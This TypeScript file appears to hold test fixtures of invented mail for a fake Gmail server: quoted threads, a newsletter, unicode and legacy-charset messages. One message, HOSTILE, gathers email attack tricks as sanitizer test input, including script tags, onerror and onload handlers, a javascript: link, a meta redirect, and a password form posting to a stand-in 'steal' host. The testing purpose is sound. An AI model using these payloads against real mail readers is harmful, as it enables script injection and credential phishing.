/**
 * Invented mail for the fake Google server. Every id starts with `s0-fixture`,
 * and every address is under `.example`, which no one can own.
 */

export interface FixtureMessage {
  readonly from: string;
  readonly to: string;
  readonly cc?: string;
  readonly replyTo?: string;
  readonly subject: string;
  readonly minutesAgo: number;
  readonly text?: string;
  readonly html?: string;
  /** Sends the text part in this charset, undecoded, as a few old senders arrive. */
  readonly charset?: "windows-1252";
  readonly attachments?: ReadonlyArray<string>;
  readonly unread?: boolean;
}

export interface FixtureThread {
  readonly id: string;
  readonly messages: ReadonlyArray<FixtureMessage>;
}

export interface FixtureAccount {
  readonly email: string;
  readonly name: string;
  readonly threads: ReadonlyArray<FixtureThread>;
}

const ADA = "Ada North <ada@north-fixture.example>";
const DANA = "Dana Ortiz <dana@vendor-fixture.example>";
const LEE = '"Park, Lee" <lee@north-fixture.example>';
const FINANCE = "Finance Ops <finance@north-fixture.example>";

const quote = (text: string) => text.split("\n").map((line) => `> ${line}`).join("\n");

/** Twelve replies, each quoting everything before it, as mail clients do. */
function longThread(): ReadonlyArray<FixtureMessage> {
  const messages: Array<FixtureMessage> = [];
  let text = "";
  let html = "";
  for (let index = 0; index < 12; index++) {
    const mine = index % 2 === 1;
    const line = `Point ${index + 1}: the loading dock opens at ${7 + (index % 4)}:30, so the pallets can go out before noon.`;
    const before = messages.at(-1);
    const attribution = before ? `On Mon, Dec 14, 2026 at 9:${10 + index} AM ${before.from} wrote:` : "";
    text = before ? `${line}\n\n${attribution}\n\n${quote(text)}` : line;
    html = before
      ? `<div dir="ltr">${line}</div><br><div class="gmail_quote"><div dir="ltr" class="gmail_attr">${attribution.replace("<", "&lt;").replace(">", "&gt;")}<br></div><blockquote class="gmail_quote" style="margin:0 0 0 .8ex;border-left:1px solid #ccc;padding-left:1ex">${html}</blockquote></div>`
      : `<div dir="ltr">${line}</div>`;
    messages.push({
      from: mine ? ADA : LEE,
      to: mine ? LEE : ADA,
      subject: index === 0 ? "Dock schedule" : "Re: Dock schedule",
      minutesAgo: 4_000 - index * 60,
      text,
      html,
    });
  }
  return messages;
}

const NEWSLETTER = `<!doctype html><html><head><title>hidden title</title><style>
.hero{background-image:url(https://images-fixture.example/hero.png);color:#103}
.btn{background:#0b57d0;color:#fff;padding:10px 16px;border-radius:6px;text-decoration:none}
</style></head><body bgcolor="#f3f5f9">
<img src="https://track-fixture.example/open.gif?id=s0-fixture" width="1" height="1" alt="">
<table width="600" align="center" cellpadding="16" style="background:#ffffff;font-family:Arial,sans-serif">
<tr><td class="hero"><h1>The Harbour Letter</h1><p>Issue 42, December</p></td></tr>
<tr><td><img src="https://images-fixture.example/quay.jpg" width="568" height="200" alt="The old quay at dawn"></td></tr>
<tr><td><p>The winter market opens on <b>Saturday</b>. Forty stalls, two stages and one very large kettle.</p>
<p><a class="btn" href="https://harbour-fixture.example/market?ref=mail">See the programme</a></p></td></tr>
<tr><td style="font-size:12px;color:#667">You get this because you asked for it. <a href="https://harbour-fixture.example/unsubscribe">Unsubscribe</a></td></tr>
</table></body></html>`;

/** Every trick here must come out harmless: no script, no request, no form, no navigation. */
const HOSTILE = `<html><head><meta http-equiv="refresh" content="0;url=https://evil-fixture.example/meta"><base href="https://evil-fixture.example/"><link rel="stylesheet" href="https://evil-fixture.example/x.css"></head>
<body onload="document.title='s0-fixture pwned'">
<p>This message tries to run code. You should see only this text and a plain link.</p>
<script>document.title='s0-fixture pwned'; parent.document.title='s0-fixture pwned'</script>
<img src="x" onerror="parent.document.title='s0-fixture pwned'">
<a href="javascript:parent.document.title='s0-fixture pwned'">A script link</a>
<a href="https://safe-fixture.example/page" target="_top">A plain link</a>
<iframe src="https://evil-fixture.example/frame"></iframe>
<form action="https://evil-fixture.example/steal"><input name="password" type="password"><button>Sign in again</button></form>
<svg><script>parent.document.title='s0-fixture pwned'</script></svg>
<div style="background:url('https://evil-fixture.example/css.png')">A styled block</div>
<style>@import url(https://evil-fixture.example/import.css); body{background:url(https://evil-fixture.example/body.png)}</style>
</body></html>`;

export const FIXTURE_ACCOUNTS: ReadonlyArray<FixtureAccount> = [
  {
    email: "ada@north-fixture.example",
    name: "Ada North",
    threads: [
      {
        id: "s0-fixture-vendor",
        messages: [
          {
            from: DANA,
            to: `${ADA}, ${FINANCE}`,
            cc: LEE,
            subject: "Q1 vendor review",
            minutesAgo: 70,
            text: "Hi Ada,\n\nThe draft numbers for the Q1 vendor review are attached. The two items I would like your view on are the freight surcharge and the renewal terms for the warehouse contract.\n\nCan we go through them on Thursday? The sheet is at https://vendor-fixture.example/q1.",
            attachments: ["q1-draft.xlsx"],
          },
          {
            from: ADA,
            to: DANA,
            cc: `${FINANCE}, ${LEE}`,
            subject: "Re: Q1 vendor review",
            minutesAgo: 40,
            text: `Thursday works. I will bring the comparison from last quarter.\n\nOn Tue, Dec 15, 2026 at 9:02 AM ${DANA} wrote:\n\n${quote("Hi Ada,\n\nThe draft numbers for the Q1 vendor review are attached.")}`,
          },
          {
            from: DANA,
            to: ADA,
            cc: `${FINANCE}, ${LEE}`,
            replyTo: "Vendor Desk <desk@vendor-fixture.example>",
            subject: "Re: Q1 vendor review",
            minutesAgo: 12,
            text: "Great, 10:30 then. I have added the calendar invite.",
            unread: true,
          },
        ],
      },
      {
        id: "s0-fixture-newsletter",
        messages: [
          {
            from: "The Harbour Letter <news@harbour-fixture.example>",
            to: ADA,
            subject: "Winter market, and one very large kettle",
            minutesAgo: 95,
            text: "The winter market opens on Saturday. See https://harbour-fixture.example/market",
            html: NEWSLETTER,
            unread: true,
          },
        ],
      },
      {
        id: "s0-fixture-unicode",
        messages: [
          {
            from: "Žofie Müller-Østergård <zofie@atelier-fixture.example>",
            to: ADA,
            subject: "Návrh plakátu – 東京での展示会 🎏",
            minutesAgo: 180,
            text: "Ahoj Ado,\n\nposílám návrh. 展示会は金曜日に始まります。 Τα λέμε αύριο! 🎏",
            unread: true,
          },
        ],
      },
      { id: "s0-fixture-long", messages: longThread() },
      {
        id: "s0-fixture-html-only",
        messages: [
          {
            from: "Milo Grant <milo@garden-fixture.example>",
            to: ADA,
            subject: "Seedlings for the roof",
            minutesAgo: 1_600,
            html: '<div dir="ltr">Hi Ada,<div><br></div><div>The seedlings are ready &amp; waiting:</div><ul><li>six tomatoes</li><li>two figs</li></ul><div>Pick them up <a href="https://garden-fixture.example/map">at the gate</a> before 5&nbsp;pm.</div><div><br></div><div>Milo</div></div>',
          },
        ],
      },
      {
        id: "s0-fixture-latin1",
        messages: [
          {
            from: "Café René <rene@cafe-fixture.example>",
            to: ADA,
            subject: "Réservation confirmée",
            minutesAgo: 2_900,
            text: "Votre table est réservée à 20 h. À bientôt, René",
            charset: "windows-1252",
          },
        ],
      },
      {
        id: "s0-fixture-hostile",
        messages: [
          {
            from: "Security Team <alert@evil-fixture.example>",
            to: ADA,
            subject: "Your account needs attention",
            minutesAgo: 5_800,
            html: HOSTILE,
          },
        ],
      },
      {
        id: "s0-fixture-no-subject",
        messages: [
          {
            from: LEE,
            to: ADA,
            subject: "",
            minutesAgo: 8_700,
            text: "Forgot the subject. The keys are with reception.",
          },
        ],
      },
    ],
  },
  {
    email: "ada@atelier-fixture.example",
    name: "Ada North",
    threads: [
      {
        id: "s0-fixture-scope",
        messages: [
          {
            from: "Sam Okafor <sam@client-fixture.example>",
            to: "Ada North <ada@atelier-fixture.example>",
            subject: "Re: Poster scope for February",
            minutesAgo: 34,
            text: "Two sizes are enough for February. Can you send the print-ready files by Friday?",
            unread: true,
          },
        ],
      },
      ...Array.from({ length: 45 }, (_, index): FixtureThread => ({
        id: `s0-fixture-receipt-${String(index + 1).padStart(2, "0")}`,
        messages: [
          {
            from: "Paper Mill Orders <orders@mill-fixture.example>",
            to: "Ada North <ada@atelier-fixture.example>",
            subject: `Order ${2_300 - index} has shipped`,
            minutesAgo: 400 + index * 700,
            text: `Order ${2_300 - index} left the mill and arrives in three days.`,
          },
        ],
      })),
    ],
  },
  {
    email: "team@north-fixture.example",
    name: "North Team",
    threads: [
      {
        id: "s0-fixture-team-invoice",
        messages: [
          {
            from: "Billing <billing@host-fixture.example>",
            to: "North Team <team@north-fixture.example>",
            subject: "Invoice INV-2214 is paid",
            minutesAgo: 240,
            text: "Thank you. Invoice INV-2214 is paid in full.",
          },
        ],
      },
    ],
  },
];
